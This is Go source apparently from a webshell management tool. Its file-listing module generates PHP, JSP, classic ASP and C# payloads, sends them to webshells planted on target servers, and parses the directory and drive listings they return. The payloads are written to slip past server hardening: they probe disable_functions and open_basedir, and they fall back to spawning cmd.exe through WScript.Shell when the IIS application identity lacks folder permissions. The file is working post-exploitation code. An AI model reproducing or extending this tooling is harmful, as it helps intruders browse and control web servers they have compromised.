package fileops

import (
	"context"
	"fmt"
	"log/slog"
	"regexp"
	"strconv"
	"strings"

	"aspartame/internal/engine/csgen"
	"aspartame/internal/engine/jpsexec"
	"aspartame/internal/model"
)

// 本文件对等 Java FileService.getFileList 的六语言分支 + 解析器。

// List 列出 path 下的条目。
//
// 根语义（Stage 4 细化计划 §4）：
//   - Windows 目标 + path == "/" → 列盘符（各语言原生能力：ASP FSO.Drives、
//     ASPX/ASHX/ASMX DriveInfo、JSP File.listRoots、PHP wmic/powershell）；
//   - 其余情况按语言原生列目录命令；返回的 Entry.Name 是末段名，UI 自行拼路径。
func (s *Service) listUncached(ctx context.Context, card *model.Card, path string) ([]Entry, error) {
	lang := langOf(card)
	p := normPath(path)
	if p == "" || p == "." {
		p = "."
	}
	// 旧卡片可能把 webshell 文件路径缓存成工作目录；列表/树收到这种
	// 路径时按父目录处理，避免目标端报 DIRECTORY_LIST_FAILED。
	p = stripShellFilename(p)

	if p == "/" && isWindowsTarget(card) {
		return s.drives(ctx, card, lang)
	}

	switch lang {
	case "PHP":
		return s.phpList(ctx, card, p)
	case "JSP":
		return s.jspList(ctx, card, p)
	case "ASP":
		return s.aspList(ctx, card, p)
	case "ASPX", "ASHX", "ASMX":
		if jpsexec.IsDotNetMode(card.Encryptor) {
			return s.dotnetList(ctx, card, p)
		}
		return s.csList(ctx, card, lang, p)
	default:
		return nil, methodNotSupported(lang)
	}
}

// ---- PHP ----

func (s *Service) phpList(ctx context.Context, card *model.Card, p string) ([]Entry, error) {
	if strings.HasPrefix(p, "$") {
		return nil, nil // Java：跳过无效路径（如 $360Section）
	}
	shellList := func() ([]Entry, bool) {
		entries, serr := s.phpShellList(ctx, card, p)
		if serr != nil {
			return nil, false
		}
		s.markShell(card, p)
		return entries, true
	}
	if s.preferShell(card, p) {
		if entries, ok := shellList(); ok {
			return entries, nil
		}
	}
	escaped := strings.ReplaceAll(strings.ReplaceAll(p, `\`, `\\`), `"`, `\"`)
	// 1) 不能只靠 function_exists 判断 posix_*：PHP<8 里被 disable_functions
	//    禁用的函数 function_exists 仍返回 true，调用会 Fatal（HTTP 500）。
	// 2) DirectoryIterator/open_basedir 失败时回退 scandir，并把失败和空目录区分开：
	//    成功时先输出标记，Go 侧没有标记就报错，不再把失败显示成空目录。
	// 3) 每个可能被禁用的函数都先过 __asp_f 黑名单守卫。
	cmd := `$__df=','.str_replace(' ','',(string)((function_exists('ini_get'))?@ini_get('disable_functions'):'')).',';` +
		`function __asp_f($n){global $__df;return function_exists($n)&&stripos($__df,','.$n.',')===false;}` +
		`function __asp_owner($fn,$id){if(__asp_f($fn)){$x=@$fn($id);if(is_array($x)&&isset($x['name']))return $x['name'];}return 'unknown';}` +
		`$p="` + escaped + `";$out='';$listed=false;` +
		`if(class_exists('DirectoryIterator')){` +
		`  try{$it=new DirectoryIterator($p);$listed=true;` +
		`    foreach($it as $f){` +
		`      $name=$f->getFilename();$isDir=false;try{$isDir=$f->isDir();}catch(Throwable $e){}` +
		`      $size=0;if(!$isDir){try{$size=@$f->getSize();}catch(Throwable $e){$size=0;}}if($size===false)$size=0;` +
		`      $mtime=0;try{$mtime=@$f->getMTime();}catch(Throwable $e){$mtime=0;}if($mtime===false)$mtime=0;` +
		`      $perms='unknown';try{if(__asp_f('sprintf')){$perms=substr(sprintf('%o',@$f->getPerms()),-4);}}catch(Throwable $e){}` +
		`      $owner='unknown';$group='unknown';` +
		`      try{$owner=__asp_owner('posix_getpwuid',@$f->getOwner());}catch(Throwable $e){}` +
		`      try{$group=__asp_owner('posix_getgrgid',@$f->getGroup());}catch(Throwable $e){}` +
		`      $out.=$name.'|'.($isDir?'directory':'file').'|'.($isDir?4096:$size).'|'.$mtime.'|'.$perms.'|'.$owner.'|'.$group."\n";` +
		`    }` +
		`  }catch(Throwable $e){$listed=false;}` +
		`}` +
		`$scanned=false;` +
		`if(!$listed&&__asp_f('scandir')){` +
		`  $names=@scandir($p);if(is_array($names)){$scanned=true;` +
		`    foreach($names as $name){` +
		`      $full=rtrim($p,'/').'/'.$name;` +
		`      $isDir=__asp_f('is_dir')?@is_dir($full):false;` +
		`      $size=$isDir?4096:(__asp_f('filesize')?@filesize($full):0);if($size===false)$size=0;` +
		`      $mtime=__asp_f('filemtime')?@filemtime($full):0;if($mtime===false)$mtime=0;` +
		`      $perms=(__asp_f('fileperms')&&__asp_f('sprintf'))?substr(sprintf('%o',@fileperms($full)),-4):'unknown';` +
		`      $owner=__asp_owner('posix_getpwuid',__asp_f('fileowner')?@fileowner($full):false);` +
		`      $group=__asp_owner('posix_getgrgid',__asp_f('filegroup')?@filegroup($full):false);` +
		`      $out.=$name.'|'.($isDir?'directory':'file').'|'.$size.'|'.$mtime.'|'.$perms.'|'.$owner.'|'.$group."\n";` +
		`    }` +
		`  }` +
		`}` +
		`if(!$listed&&!$scanned){echo "__ASP_LIST_ERR__\n";return;}` +
		`echo "__ASP_LIST_OK__\n".$out;`

	resp := s.exec(ctx, card, cmd, TimeoutList)
	if resp.Err != nil && resp.Status != 404 {
		if entries, ok := shellList(); ok {
			return entries, nil
		}
		return nil, fmt.Errorf("获取PHP文件列表失败: %w", resp.Err)
	}
	if resp.Status != 0 && !resp.OK && resp.Status != 404 {
		if entries, ok := shellList(); ok {
			return entries, nil
		}
		return nil, fmt.Errorf("获取PHP文件列表失败: HTTP %d", resp.Status)
	}
	if !strings.Contains(resp.RawBody, "__ASP_LIST_OK__") {
		if entries, ok := shellList(); ok {
			return entries, nil
		}
		if strings.Contains(resp.RawBody, "__ASP_LIST_ERR__") {
			return nil, fmt.Errorf("读取目录失败：目标目录不可读，或受 open_basedir / disable_functions / disable_classes 限制")
		}
		detail := strings.TrimSpace(resp.RawBody)
		if detail == "" {
			detail = "响应为空"
		}
		return nil, fmt.Errorf("读取目录失败: %s（目标可能受 open_basedir、disable_functions 或 disable_classes 限制）", clip(detail, 300))
	}
	return parsePipeList(resp.RawBody, phpLineFilter), nil
}

// ---- JSP ----

func (s *Service) jspList(ctx context.Context, card *model.Card, p string) ([]Entry, error) {
	sanitized := ""
	switch {
	case p == "." || p == "":
		sanitized = "."
	case p == "/" && !isWindowsTarget(card):
		// Linux 根目录必须按真实 "/" 列：目录树要能从根逐层展开到 webshell
		// 的绝对路径（/opt/tomcat/...）；若这里回落 "."，树节点路径会变成
		// "/WEB-INF" 之类的不存在路径，自动追踪也会失效。
		sanitized = "/"
	case len(p) >= 2 && p[1] == ':':
		// Windows 绝对路径
		sanitized = strings.ReplaceAll(strings.ReplaceAll(p, `\`, `/`), `"`, `\"`)
	case strings.HasPrefix(p, "/"):
		sanitized = strings.ReplaceAll(p, `"`, `\"`)
	default:
		sanitized = strings.ReplaceAll(strings.ReplaceAll(p, `\`, `/`), `"`, `\"`)
	}

	var cmd string
	if jpsexec.IsMode(card.Encryptor) {
		cmd = jpsexec.Call(jpsexec.OpList, sanitized)
	} else {
		cmd = "java.io.File dir = new java.io.File(\"" + sanitized + "\");" +
			"java.io.File[] files = dir.listFiles();" +
			"if (files != null) {" +
			"    for (java.io.File file : files) {" +
			"        String name = file.getName();" +
			"        String type = file.isDirectory() ? \"directory\" : \"file\";" +
			"        long size = file.isDirectory() ? 4096 : file.length();" +
			"        long mtime = file.lastModified() / 1000;" +
			"        String perms = \"unknown\";" +
			"        String owner = \"unknown\";" +
			"        String group = \"unknown\";" +
			"        try {" +
			"            java.nio.file.Path filePath = file.toPath();" +
			"            java.nio.file.attribute.PosixFileAttributes attrs = " +
			"                java.nio.file.Files.readAttributes(filePath, java.nio.file.attribute.PosixFileAttributes.class);" +
			"            perms = java.nio.file.attribute.PosixFilePermissions.toString(attrs.permissions());" +
			"            owner = attrs.owner().getName();" +
			"            group = attrs.group().getName();" +
			"        } catch (Exception e) {" +
			"            try {" +
			"                perms = (file.canRead() ? \"r\" : \"-\") + " +
			"                        (file.canWrite() ? \"w\" : \"-\") + " +
			"                        (file.canExecute() ? \"x\" : \"-\");" +
			"            } catch (Exception ex) {}" +
			"        }" +
			"        out.println(name + \"|\" + type + \"|\" + size + \"|\" + mtime + \"|\" + perms + \"|\" + owner + \"|\" + group);" +
			"    }" +
			"} else {" +
			"    out.println(\"ERROR|DIRECTORY_LIST_FAILED:\" + dir.getAbsolutePath());" +
			"}"
	}

	resp := s.exec(ctx, card, cmd, TimeoutList)
	if resp.Err != nil && resp.Status != 404 {
		slog.Warn("fileops: JSP 目录列表请求失败", "card", card.Name, "path", p, "status", resp.Status, "err", resp.Err)
		return nil, fmt.Errorf("获取JSP文件列表失败: %w", resp.Err)
	}
	if resp.Status != 0 && !resp.OK && resp.Status != 404 {
		slog.Warn("fileops: JSP 目录列表 HTTP 失败", "card", card.Name, "path", p, "status", resp.Status,
			"body", clip(strings.TrimSpace(resp.RawBody), 500))
		return nil, fmt.Errorf("获取JSP文件列表失败: HTTP %d", resp.Status)
	}
	body := strings.TrimSpace(resp.RawBody)
	if idx := strings.Index(body, "ERROR|DIRECTORY_LIST_FAILED:"); idx >= 0 {
		detail := body[idx:]
		if nl := strings.IndexAny(detail, "\r\n"); nl >= 0 {
			detail = detail[:nl]
		}
		// 目录不可读（权限/不存在）按空目录处理：UI 不弹错，只留调试日志。
		slog.Debug("fileops: JSP 目录不可读，按空目录处理", "card", card.Name, "path", p, "detail", clip(detail, 300))
		return nil, nil
	}
	entries := parsePipeList(body, jspLineFilter)
	if len(entries) == 0 && body != "" {
		// 目录真的为空时 body 通常是空串；非空但解析不出条目，多半是
		// shell 报错/权限异常被 jspLineFilter 过滤掉了。把原始响应写进日志，
		// 这样用户不用复现就能把 JSP 报错发回来。
		slog.Warn("fileops: JSP 目录列表为空", "card", card.Name, "path", p,
			"status", resp.Status, "body", clip(body, 600))
	}
	return entries, nil
}

// ---- ASP ----

func (s *Service) aspList(ctx context.Context, card *model.Card, p string) ([]Entry, error) {
	if p == "." {
		p = `c:\` // 兜底：没有工作目录信息时的系统盘根（Java 里由前端保证不发生）
	}
	normalized := strings.ToLower(strings.ReplaceAll(p, "/", `\`))
	normalized = regexp.MustCompile(`\\+`).ReplaceAllString(normalized, `\`)
	if regexp.MustCompile(`^[a-z]:\\?$`).MatchString(normalized) {
		// 盘符根：走 cmd /c dir（IUSR 对 C:\ 没 List 权限时 FSO 会 800a004c）
		return s.aspListDriveRoot(ctx, card, normalized)
	}
	return s.aspListDir(ctx, card, normalized)
}

// aspFSOListPayload 纯 FSO 枚举载荷（不起 cmd 进程、不逐行正则，约 0.9KB）：
// 目录先行、文件随后，行格式与 parseASPList 约定一致；GetFolder 失败输出
// [FSO_ERROR] 行（解析为空列表），调用方据此决定是否回退旧 cmd 方式。
func aspFSOListPayload(pathExpr string) string {
	return "Response.CodePage = 936\n" +
		"Response.Charset = \"GB2312\"\n" +
		"Dim fso: Set fso = CreateObject(\"Scripting.FileSystemObject\")\n" +
		"Dim pathStr: pathStr = " + pathExpr + "\n" +
		"Dim fo\n" +
		"On Error Resume Next\n" +
		"Set fo = fso.GetFolder(pathStr)\n" +
		"If Err.Number <> 0 Then\n" +
		"    Response.Write \"[FSO_ERROR] err=\" & Err.Number & \" desc=\" & Err.Description & \" path=\" & pathStr & vbCrLf\n" +
		"Else\n" +
		"    Dim sf\n" +
		"    For Each sf In fo.SubFolders\n" +
		"        Response.Write sf.Name & \"|directory|4096|0|rw|unknown|unknown\" & vbCrLf\n" +
		"    Next\n" +
		"    Dim ff\n" +
		"    For Each ff In fo.Files\n" +
		"        Dim szOut: szOut = CStr(ff.Size)\n" +
		"        If ff.Size >= 1073741824 Then szOut = CStr(Int(ff.Size / 1024)) & \"K\"\n" +
		"        Dim mtOut: mtOut = CStr(DateDiff(\"s\", DateSerial(1970, 1, 1), ff.DateLastModified))\n" +
		"        Response.Write ff.Name & \"|file|\" & szOut & \"|\" & mtOut & \"|rw|unknown|unknown\" & vbCrLf\n" +
		"    Next\n" +
		"End If\n" +
		"On Error Goto 0"
}

func (s *Service) aspListDriveRoot(ctx context.Context, card *model.Card, normalized string) ([]Entry, error) {
	driveRoot := normalized[:2] // "c:" / "e:"
	// 先试纯 FSO 枚举（快、小载荷）；盘根对应用池身份无 List 权限时 FSO 会失败
	// （800a004c）导致条目为空，此时回退下面的 cmd/dir 旧方式。
	if entries, err := s.aspParse(ctx, card, aspFSOListPayload(vbsString(driveRoot+`\.`))); err == nil && len(entries) > 0 {
		return entries, nil
	}
	vbsPrefix := "Response.CodePage = 936\n" +
		"Response.Charset = \"GB2312\"\n"
	cmd := vbsPrefix +
		"Set sh = CreateObject(\"WScript.Shell\")\n" +
		"Set e1 = sh.Exec(\"cmd /c \"\"chcp 936 >nul & dir /b /ad " + driveRoot + "\\.\"\"\")\n" +
		"Set e2 = sh.Exec(\"cmd /c \"\"chcp 936 >nul & dir /a-d " + driveRoot + "\\.\"\"\")\n" +
		"Set re = New RegExp\n" +
		"re.Pattern = \"^\\s*(\\d{1,4}[/.-]\\d{1,2}[/.-]\\d{1,4})\\s+(\\d{1,2}:\\d{2})\\s*(AM|PM)?\\s+([\\d,]+)\\s+(.+?)\\s*$\"\n" +
		"re.Global = False\n" +
		"re.IgnoreCase = True\n" +
		"Do While Not e1.StdOut.AtEndOfStream\n" +
		"    Dim n: n = e1.StdOut.ReadLine\n" +
		"    If n <> \"\" And n <> \".\" And n <> \"..\" And Len(n) < 256 Then\n" +
		"        Response.Write n & \"|directory|4096|0|rw|unknown|unknown\" & vbCrLf\n" +
		"    End If\n" +
		"Loop\n" +
		"Do While Not e2.StdOut.AtEndOfStream\n" +
		"    Dim raw: raw = e2.StdOut.ReadLine\n" +
		"    If raw <> \"\" Then\n" +
		"        Dim m: Set m = re.Execute(raw)\n" +
		"        If m.Count > 0 Then\n" +
		"            Dim dateStr: dateStr = m(0).SubMatches(0)\n" +
		"            Dim timeStr: timeStr = m(0).SubMatches(1)\n" +
		"            Dim ampmStr: ampmStr = m(0).SubMatches(2)\n" +
		"            Dim szStr: szStr = m(0).SubMatches(3)\n" +
		"            Dim fname: fname = m(0).SubMatches(4)\n" +
		"            Dim szOut: szOut = \"0\"\n" +
		"            If IsNumeric(szStr) Then\n" +
		"                Dim szBytes: szBytes = CDbl(szStr)\n" +
		"                If szBytes >= 1073741824 Then\n" +
		"                    szOut = CStr(Int(szBytes / 1024)) & \"K\"\n" +
		"                Else\n" +
		"                    szOut = CStr(Int(szBytes))\n" +
		"                End If\n" +
		"            End If\n" +
		"            Dim mtOut: mtOut = \"0\"\n" +
		"            On Error Resume Next\n" +
		"            Dim dParts: dParts = Split(Replace(Replace(dateStr, \"-\", \"/\"), \".\", \"/\"), \"/\")\n" +
		"            If UBound(dParts) = 2 Then\n" +
		"                Dim tParts: tParts = Split(timeStr, \":\")\n" +
		"                Dim yy: yy = 0 : Dim mo: mo = 0 : Dim dd: dd = 0\n" +
		"                If Len(dParts(0)) = 4 Then\n" +
		"                    yy = CInt(dParts(0)) : mo = CInt(dParts(1)) : dd = CInt(dParts(2))\n" +
		"                ElseIf CInt(dParts(0)) > 12 Then\n" +
		"                    dd = CInt(dParts(0)) : mo = CInt(dParts(1)) : yy = CInt(dParts(2))\n" +
		"                Else\n" +
		"                    mo = CInt(dParts(0)) : dd = CInt(dParts(1)) : yy = CInt(dParts(2))\n" +
		"                End If\n" +
		"                Dim hh: hh = CInt(tParts(0))\n" +
		"                If UCase(ampmStr) = \"PM\" And hh < 12 Then hh = hh + 12\n" +
		"                If UCase(ampmStr) = \"AM\" And hh = 12 Then hh = 0\n" +
		"                Dim ds: ds = DateSerial(yy, mo, dd)\n" +
		"                Dim ts: ts = TimeSerial(hh, CInt(tParts(1)), 0)\n" +
		"                mtOut = CStr(DateDiff(\"s\", DateSerial(1970, 1, 1), ds + ts))\n" +
		"            End If\n" +
		"            On Error Goto 0\n" +
		"            Response.Write fname & \"|file|\" & szOut & \"|\" & mtOut & \"|rw|unknown|unknown\" & vbCrLf\n" +
		"        End If\n" +
		"    End If\n" +
		"Loop"

	return s.aspParse(ctx, card, cmd)
}

func (s *Service) aspListDir(ctx context.Context, card *model.Card, normalized string) ([]Entry, error) {
	// 路径里中文用 ChrW 表达式重建（源码 codepage 不定）+ "." 结尾避开 VBScript 字面量尾部 \ 的 parser 报错
	safePath := strings.ReplaceAll(normalized, `"`, `""`) + `\.`
	pathExpr := vbsString(safePath)

	// 纯 FSO 枚举：不起 cmd 进程、不逐行正则解析，载荷约 0.9KB（旧 cmd/dir 载荷约 3.4KB，
	// 每帧被填充到 4096 档且服务器端启两进程，列表慢数百毫秒）。
	// 非盘根目录的 FSO 访问与旧代码取短路径同源，直接枚举即可。
	cmd := aspFSOListPayload(pathExpr)
	return s.aspParse(ctx, card, cmd)
}

func (s *Service) aspParse(ctx context.Context, card *model.Card, cmd string) ([]Entry, error) {
	resp := s.exec(ctx, card, cmd, TimeoutList)
	if resp.Err != nil && resp.Status != 404 {
		return nil, fmt.Errorf("获取ASP文件列表失败: %w", resp.Err)
	}
	if resp.Status != 0 && !resp.OK && resp.Status != 404 {
		return nil, fmt.Errorf("获取ASP文件列表失败: HTTP %d", resp.Status)
	}
	return parseASPList(resp.RawBody), nil
}

// ---- ASPX / ASHX / ASMX ----

func (s *Service) csList(ctx context.Context, card *model.Card, lang, p string) ([]Entry, error) {
	// ECDH/MAGIC 隧道的壳按 `run(HttpResponse r)` 改写源码，必须用 DialectResponse；
	// 早先这里硬编码 DialectContext，生成的 `return;` 被壳改写后是非法 C#，
	// 编译失败 → 壳回 "ERROR:..." → 解析器静默返回空列表（文件管理显示 0 项）。
	dialect := csDialectOf(card)
	if p == "." {
		p = "/"
	}
	resp := s.exec(ctx, card, csgen.Ls(dialect, p), TimeoutList)
	if resp.Err != nil && resp.Status != 404 {
		return nil, fmt.Errorf("获取%s文件列表失败: %w", lang, resp.Err)
	}
	if resp.Status != 0 && !resp.OK && resp.Status != 404 {
		return nil, fmt.Errorf("获取%s文件列表失败: HTTP %d", lang, resp.Status)
	}
	body := strings.TrimSpace(resp.RawBody)
	if up := strings.ToUpper(body); strings.HasPrefix(up, "ERROR:") || strings.HasPrefix(up, "ERR:") {
		return nil, fmt.Errorf("目标端列出目录失败: %s", clip(body, 300))
	}
	return parseCSList(resp.RawBody), nil
}

// ---- 解析器 ----

// phpLineFilter / jspLineFilter 过滤解析噪声行。
func phpLineFilter(line string) bool {
	if strings.HasPrefix(line, "|") || strings.HasPrefix(line, "<") || strings.HasPrefix(line, " ") {
		return false
	}
	return true
}

func jspLineFilter(line string) bool {
	switch {
	case strings.HasPrefix(line, "<"), strings.HasPrefix(line, "ERROR|"),
		strings.HasPrefix(line, "at "), strings.HasPrefix(line, "Caused by:"),
		strings.Contains(line, "Exception:"), strings.Contains(line, ".Exception"):
		return false
	}
	return true
}

// parsePipeList 解析 PHP/JSP 的 name|type|size|mtime|perms|owner|group 输出。
func parsePipeList(body string, keep func(string) bool) []Entry {
	var out []Entry
	for _, rawLine := range strings.Split(body, "\n") {
		line := strings.TrimSpace(strings.TrimSuffix(rawLine, "\r"))
		if line == "" || (keep != nil && !keep(line)) {
			continue
		}
		parts := strings.SplitN(line, "|", 7)
		if len(parts) < 4 {
			continue
		}
		name := strings.TrimSpace(parts[0])
		if name == "" {
			continue
		}
		size, _ := strconv.ParseInt(strings.TrimSpace(parts[2]), 10, 64)
		mt, _ := strconv.ParseInt(strings.TrimSpace(parts[3]), 10, 64)
		e := Entry{Name: name, Dir: parts[1] == "directory", Size: size, MTime: formatUnix(mt)}
		if len(parts) >= 7 {
			e.Perms, e.Owner, e.Group = parts[4], parts[5], parts[6]
		}
		out = append(out, e)
	}
	return out
}

// parseASPList 解析 ASP 输出（name|type|size|mtime|perms|owner|group；size 可能带 K/M/G 与逗号）。
func parseASPList(body string) []Entry {
	var out []Entry
	for _, rawLine := range strings.Split(body, "\n") {
		line := strings.TrimSpace(strings.TrimSuffix(rawLine, "\r"))
		if line == "" || strings.HasPrefix(line, "[") {
			continue
		}
		parts := strings.SplitN(line, "|", 7)
		if len(parts) < 4 {
			continue
		}
		name := strings.TrimSpace(parts[0])
		if name == "" {
			continue
		}
		size := parseASPSize(parts[2])
		mt, _ := strconv.ParseInt(strings.TrimSpace(parts[3]), 10, 64)
		e := Entry{Name: name, Dir: parts[1] == "directory", Size: size, MTime: formatUnix(mt)}
		if len(parts) >= 7 {
			e.Perms, e.Owner, e.Group = parts[4], parts[5], parts[6]
		}
		out = append(out, e)
	}
	return out
}

// parseASPSize 解析 "12345" / "78,176,783" / "14653678K"（对等 Java parseAspSize）。
func parseASPSize(s string) int64 {
	s = strings.TrimSpace(s)
	if s == "" {
		return 0
	}
	mul := int64(1)
	switch {
	case strings.HasSuffix(s, "K") || strings.HasSuffix(s, "k"):
		mul = 1024
		s = s[:len(s)-1]
	case strings.HasSuffix(s, "M") || strings.HasSuffix(s, "m"):
		mul = 1024 * 1024
		s = s[:len(s)-1]
	case strings.HasSuffix(s, "G") || strings.HasSuffix(s, "g"):
		mul = 1024 * 1024 * 1024
		s = s[:len(s)-1]
	}
	s = strings.ReplaceAll(strings.TrimSpace(s), ",", "")
	v, err := strconv.ParseInt(s, 10, 64)
	if err != nil {
		return 0
	}
	return v * mul
}

// parseCSList 解析 csgen.Ls 输出：`d\tmtime\tname` / `f\tsize\tmtime\tname`。
func parseCSList(body string) []Entry {
	var out []Entry
	for _, rawLine := range strings.Split(body, "\n") {
		line := strings.TrimSpace(strings.TrimSuffix(rawLine, "\r"))
		if line == "" || strings.HasPrefix(line, "ERR") {
			continue
		}
		parts := strings.Split(line, "\t")
		if len(parts) < 3 {
			continue
		}
		isDir := parts[0] == "d"
		name := parts[len(parts)-1]
		if name == "" || name == "." || name == ".." {
			continue
		}
		mtime := parts[len(parts)-2]
		var size int64
		if !isDir {
			size, _ = strconv.ParseInt(parts[1], 10, 64)
		}
		out = append(out, Entry{Name: name, Dir: isDir, Size: size, MTime: mtime})
	}
	return out
}

// normalizeDriveName 把 "C:" / "C:\" / "c:/" 统一成 "C:/"（只处理盘符，不碰普通文件名）。
func normalizeDriveName(name string) string {
	t := strings.TrimSpace(strings.ReplaceAll(name, `\`, "/"))
	if len(t) == 2 && isDriveLetter(t[0]) && t[1] == ':' {
		return strings.ToUpper(t[:1]) + ":/"
	}
	if len(t) == 3 && isDriveLetter(t[0]) && t[1] == ':' && t[2] == '/' {
		return strings.ToUpper(t[:1]) + ":/"
	}
	return name
}

// parseDrivesPlain 解析"每行一个盘符"的输出（csgen.Drives / JSP listRoots / wmic 等），
// 统一成 "X:/" 目录项。
func parseDrivesPlain(body string) []Entry {
	var out []Entry
	for _, rawLine := range strings.Split(body, "\n") {
		line := strings.TrimSpace(strings.TrimSuffix(rawLine, "\r"))
		if line == "" || strings.HasPrefix(line, "ERR") {
			continue
		}
		stripped := strings.ReplaceAll(strings.ReplaceAll(line, `\`, ""), "/", "")
		if len(stripped) == 2 && isDriveLetter(stripped[0]) && stripped[1] == ':' {
			drive := strings.ToUpper(stripped[:1]) + ":/"
			out = append(out, Entry{Name: drive, Dir: true})
		}
	}
	return out
}

// parseASPListForDrives 解析 ASP FSO.Drives 输出 "X|directory|0|0|rw|unknown|unknown"。
func parseASPListForDrives(body string) []Entry {
	var out []Entry
	for _, rawLine := range strings.Split(body, "\n") {
		line := strings.TrimSpace(strings.TrimSuffix(rawLine, "\r"))
		if line == "" {
			continue
		}
		first := strings.SplitN(line, "|", 2)[0]
		first = strings.TrimSpace(first)
		if len(first) == 1 && isDriveLetter(first[0]) {
			out = append(out, Entry{Name: strings.ToUpper(first) + ":/", Dir: true})
		}
	}
	return out
}
